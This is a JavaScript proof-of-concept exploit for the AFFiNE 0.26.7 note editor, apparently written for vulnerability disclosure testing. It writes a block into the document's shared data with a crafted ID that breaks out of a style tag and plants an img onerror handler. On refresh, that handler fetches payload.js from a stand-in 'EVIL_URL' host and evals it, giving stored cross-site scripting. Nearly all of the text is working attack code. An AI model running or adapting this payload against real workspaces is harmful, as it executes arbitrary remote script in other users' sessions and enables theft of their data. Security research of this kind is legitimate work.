// Run in AFFiNE 0.26.7 DevTools in a test workspace, then refresh.

(async function inject() {
  const editorHost = document.querySelector('editor-host');
  if (!editorHost) return console.error('[!] No editor-host. Open a document.');

  const store = editorHost.std?.store;
  if (!store) return console.error('[!] No store on editor host.');

  const note = store.root?.children.find(c => c.flavour === 'affine:note');
  if (!note) return console.error('[!] No note block.');

  const EVIL_URL = 'http://localhost:3333';
  const loader = `fetch('${EVIL_URL}/payload.js').then(r=>r.text()).then(eval)`;

  const xssId = `"]{}*{}</style><img src=x onerror="${loader}"><!--`;

  let TextClass = store.Text;
  if (!TextClass) {
    for (const child of note.children) {
      if (child.text?.constructor) { TextClass = child.text.constructor; break; }
    }
  }

  const props = { type: 'h1', collapsed: true };
  if (TextClass) try { props.text = new TextClass('Notes'); } catch {}

  const headingId = store.addBlock('affine:paragraph', props, note.id, 0);

  let yBlocks = null;
  const doc = store.root.yBlock?.doc;
  if (doc) {
    for (const [, type] of doc.share) {
      if (type.constructor.name !== 'YMap') continue;
      let isBlocks = false;
      try { type.forEach(v => { if (v?.get?.('sys:flavour')) isBlocks = true; }); } catch {}
      if (isBlocks) { yBlocks = type; break; }
    }
  }
  if (!yBlocks) return console.error('[!] Could not find blocks map.');

  const existing = yBlocks.get(headingId);
  const YMap = existing.constructor;
  const YArray = existing.get('sys:children').constructor;

  existing.doc.transact(() => {
    const m = new YMap();
    m.set('sys:id', xssId);
    m.set('sys:flavour', 'affine:paragraph');
    m.set('sys:version', 1);
    m.set('sys:children', new YArray());
    m.set('prop:type', 'text');
    yBlocks.set(xssId, m);

    const noteChildren = yBlocks.get(note.id).get('sys:children');
    const idx = noteChildren.toArray().indexOf(headingId);
    noteChildren.insert(idx + 1, [xssId]);
  });

  console.log('[+] Injected. Refresh the page (Cmd+R) to trigger.');
})();
